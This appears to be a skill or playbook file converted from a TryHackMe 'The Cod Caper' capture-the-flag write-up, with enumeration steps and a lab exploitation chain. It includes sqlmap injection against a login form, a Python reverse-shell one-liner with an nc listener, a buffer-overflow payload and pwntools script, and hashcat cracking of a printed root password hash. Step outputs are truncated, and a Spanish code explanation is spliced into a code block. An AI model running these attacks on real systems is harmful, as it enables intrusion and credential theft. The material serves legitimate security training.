---
id: challenge-the-cod-caper-585571
name: The Cod Caper
description: Hello there my name is Pingu. I've come here to put in a request to get my fish back! My dad recently banned me from eating fish, as I wasn't eating my vegetables. He locked all the fish in a chest, and hid the key on my old pc, that he recently repurposed into a server. As all penguins are natural experts in penetration testing, I figured I could get the key myself! Unfortunately he banned every IP from Antarctica, so I am unable to do anything to the server. Therefore I call upon you my dear ally to help me get my fish back! Naturally I'll be guiding you through the process. Note: This room 
category: web
triggers: [the cod caper, sql_injection, unknown, cod, caper]
tools: [nmap, gobuster, dirb, sqlmap, wget, netcat, python, pwntools, gdb, file, hashcat, ltrace]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-661a47a7ec9e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# The Cod Caper

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-661a47a7ec9e.json` (`TECH-B4CB088882DC28D0`)
**Source validation:** `imported`

## When to use

- The Cod Caper
- sql_injection
- Unknown

## Steps

### 1. Host Enumeration

The first step is to see what ports and services are running on the target machine. Recommended Tool - nmap: Useful flags: p Used to specify which port to analyze, can also be used to specify a range of ports i.e -p 1-1000 sC Runs default scripts on the port, useful for doing basic analysis on the service running on a port A Aggressive mode, go all out and try to get as much information as possible Answer the questions below How many ports are open on the target machine? 2* What is the http-titl

**Expected:** ┌──(kali㉿kali)-[~] └─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. ________________________________________ : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : -------------------------------------- Real hackers hack time ⌛ [~] The conf

### 2. Web Enumeration

Since the only services running are SSH and Apache, it is safe to assume that we should check out the web server first for possible vulnerabilities. One of the first things to do is to see what pages are available to access on the web server. Recommended tool: gobuster Useful flags: x Used to specify file extensions i.e "php,txt,html" url Used to specify which url to enumerate wordlist Used to specify which wordlist that is appended on the url path i.e "http://url.com/word1" "http://url.com/word

**Expected:** ┌──(kali㉿kali)-[~] └─$ gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/common.txt -t 64 -k -x txt,php,py,html =============================================================== Gobuster v3.3 by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart) =============================================================== [+] Url: http://{target_ip}/ [+] Method: GET [+] Threads: 64 [+] Wordlist: /usr/share/wordlists/dirb/common.txt [+] Negative Status codes: 404 [+] User Agent: gobuster/3

### 3. Web Exploitation

The admin page seems to give us a login form. In situations like this it is always worth it to check for "low-hanging fruit". In the case of login forms one of the first things to check for is SQL Injection. Recommended Tool: sqlmap Useful Flags: u Specifies which url to attack forms Automatically selects parameters from elements on the page dump Used to retrieve data from the db once SQLI is found a Grabs just about everything from the db Answer the questions below What is the admin username? I

**Expected:** https://www.aldeid.com/wiki/Sqlmap sqli entering ' in form You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''''' at line 1 (vulnerable to sqli) using sqlmap ┌──(kali㉿kali)-[~] └─$ sqlmap -u http://{target_ip}/administrator.php --forms --dump ___ __H__ ___ ___[.]_____ ___ ___ {1.6.12#stable} |_ -| . [.] | .'| . | |___|_ [)]_|_|_|__,| _| |_|V... |_| https://sqlmap.org [!] legal disclaimer: Usage of sqlmap for att

### 4. Command Execution

It seems we have gained the ability to run commands! Since this is my old PC, I should still have a user account! Let's run a few test commands, and then try to gain access! Method 1: nc Reverse shell: This machine has been outfitted with nc, a tool that allows you to make and receive connections and send data. It is one of the most popular tools to get a reverse shell. Some great places to find reverse shell payloads are highoncoffee and Pentestmonkey After this you will have to do some additio

**Expected:** after login http://{target_ip}/2591c98b70119fe624898b1e424b5e91.php revshell https://highon.coffee/blog/reverse-shell-cheat-sheet/ python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",1337));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' ┌──(kali㉿kali)-[~] └─$ rlwrap nc -lnvp 1337 Ncat: Version 7.93 ( https://nmap.org/ncat ) Ncat: Listening on :::1337 Ncat: Listening on 0.0.0.

### 5. LinEnum

LinEnum is a bash script that searches for possible ways to priv esc. It is incredibly popular due to the sheer amount of possible methods that it checks for, and often times Linenum is one of the first things to try when you get shell access. Methods to get Linenum on the system Method 1: SCP Since you have ssh access on the machine you can use SCP to copy files over. In the case of Linenum you would run scp {path to linenum} {user}@{host}:{path}. Example: scp /opt/LinEnum.sh pingu@{target_ip}:

**Expected:** ┌──(kali㉿kali)-[~] └─$ locate LinEnum /home/kali/Downloads/LinEnum.sh ┌──(kali㉿kali)-[~] └─$ cd /home/kali/Downloads ┌──(kali㉿kali)-[~/Downloads] └─$ python3 -m http.server 80 Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ... pingu@ubuntu:~$ cd /tmp pingu@ubuntu:/tmp$ ls p systemd-private-8858506f7bd24cd1a414a769c3dfc612-systemd-timesyncd.service-oolTiU VMwareDnD pingu@ubuntu:/tmp$ wget http://{target_ip}:80/LinEnum.sh --2022-12-26 19:30:09-- http://{target_ip}/LinEnum.sh Connecting to {t

### 6. pwndbg

Luckily for us I was able to snag a copy of the source code from my dad's flash drive The SUID file seems to expect 32 characters of input, and then immediately exits. This seems to warrant further investigation. Luckily I was practicing binary exploitation back when I was using that PC, so I have tools preinstalled to examine. One of those tools is pwndbg, a plugin for GDB which allows you to better examine binary files. Run gdb /opt/secret/root and you should see a screen similar to this This

```bash
#include "unistd.h" #include "stdio.h" #include "stdlib.h" void shell(){ setuid(1000); setgid(1000); system("cat /var/backups/shadow.bak"); } void get_input(){ char buffer[32]; scanf("%s",buffer); } int main(){ get_input(); }
  

Este código es un programa escrito en lenguaje C que incluye tres funciones: "shell", "get_input" y "main".

La función "shell" utiliza las funciones "setuid" y "setgid" para establecer el ID de usuario y el ID de grupo del proceso en 1000. Luego utiliza la función "system" para ejecutar el comando "cat /var/backups/shadow.bak", que muestra el contenido del archivo "shadow.bak" en el directorio "/var/backups".

La función "get_input" declara una variable de tipo char llamada "buffer" con un tamaño de 32 bytes y luego utiliza la función "scanf" para leer una cadena de caracteres desde la entrada estándar y almacenarla en "buffer".

La función "main" es la función principal del programa y llama a la función "get_input" para leer la entrada del usuario.

En resumen, este programa lee una cadena de caracteres de la entrada estándar y luego muestra el contenido del archivo "shadow.bak" en el directorio "/var/backups". Es importante tener en cuenta que este programa también establece el ID de usuario y el ID de grupo del proceso en 1000, lo que significa que el programa se ejecutará con los permisos del usuario y el grupo con IDs 1000. Si este programa se ejecuta como root, podría tener acceso a archivos y directorios restringidos y puede representar un riesgo de seguridad.
```

**Expected:** pingu@ubuntu:/opt/secret$ file root root: setuid ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=af41c72a4c8f1a4d720315cdafa47536e92657b2, not stripped In byte architectures, **little-endian** is also known as LSB, referring to the Least Significant Byte coming first. I'll do my way :) pingu@ubuntu:/opt/secret$ python3 -m http.server Serving HTTP on 0.0.0.0 port 8000 ... {target_ip} - - [27/Dec/2022

### 7. Binary-Exploitaion: Manually

Previously we figured out that we need to provide 44 characters of input, and then we can execute whatever part of the program we want. Now the next step is to find out exactly where the shell function is in memory so we know what to set EIP to. GDB supports this as well with the disassemble command. Type disassemble shell, and this should pop up. What we're interested in is the hex memory addresses. So from what we know all we have to do is provide 44 characters, and then "0x080484cb" and the s

**Expected:** I'd already dit it :) but second method is new for me ┌──(kali㉿kali)-[~/bufferoverflow/penguin] └─$ python2 -c 'import struct;print "A"*44 + struct.pack("<I",0x080484cb)' | ./root cat: /var/backups/shadow.bak: No such file or directory zsh: done python2 -c 'import struct;print "A"*44 + struct.pack("<I",0x080484cb)' | zsh: segmentation fault ./root pingu@ubuntu:/opt/secret$ python2 -c 'import struct;print "A"*44 + struct.pack("<I",0x080484cb)' | ./root root:$6$rFK4s/vE$zkh2/RBiRZ746OW3/Q/zqTRVfrf

### 8. Binary Exploitation: The pwntools way

Pwntools is a python library dedicated to making everything we just did in the last task much simpler. However, since it is a library, it requires python knowledge to use to it's full potential, and as such everything in this task will be done using a python script. We start off the script with: from pwn import * proc = process('/opt/secret/root') This imports all the utilities from the pwntools library so we can use them in our script, and then creates a process that we can interact with using

**Expected:** ┌──(kali㉿kali)-[/tmp] └─$ python pwn.py Traceback (most recent call last): File "/tmp/pwn.py", line 1, in from pwn import * File "/tmp/pwn.py", line 2, in proc = process('/home/kali/bufferoverflow/penguin/root') NameError: name 'process' is not defined ┌──(kali㉿kali)-[/tmp] └─$ cat b.py from pwn import * proc = process('/home/kali/bufferoverflow/penguin/root') elf = ELF('/home/kali/bufferoverflow/penguin/root') shell_func = elf.symbols.shell payload = fit({ 44: shell_func # this adds the value o

### 9. Finishing the job

Now that we have the password hashes, we can crack them and get the root password! Recall from the previous outputs that our root password hash is "$6$rFK4s/vE$zkh2/RBiRZ746OW3/Q/zqTRVfrfYJfFjFc2/q.oYtoF1KglS3YWoExtT3cvA3ml9UtDS8PFzCk902AsWx00Ck.". Luckily hashcat supports cracking linux password hashes. You can find a list of hashcat modes here and rockyou.txt(a popular wordlist) here (if you don't already have it on your system) Recommended tool - Hashcat: Usage: hashcat {flags} {hashfile} {wo Documented artifact: https://hashcat.net/wiki/doku.php?id=example_hashes -m 1800 sha512crypt $6$, SHA512 (Unix) 2 ┌──(kali㉿kali)-[~/bufferoverflow/penguin] └─$ cat penguin.hash $6$rFK4s/vE$zkh2/RBiRZ746OW3/Q/zqTRVfrfYJfFjFc2/q.oYtoF1KglS3YWoExtT3cvA3ml9UtDS8PFzCk902AsWx00Ck. ┌──(kali㉿kali)-[~/bufferoverflow/penguin] └─$ hashcat -m 1800 -a 0 penguin.hash /usr/share/wordlists/rockyou.txt hashcat (v6.2.6) starting OpenCL API (OpenCL 3.0 PoCL 3.0+debian Linux, None+Asserts, RELOC, LLVM 14.0.6, SLEE

**Expected:** outputs that our root password hash is "$6$rFK4s/vE$zkh2/RBiRZ746OW3/Q/zqTRVfrfYJfFjFc2/q.

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
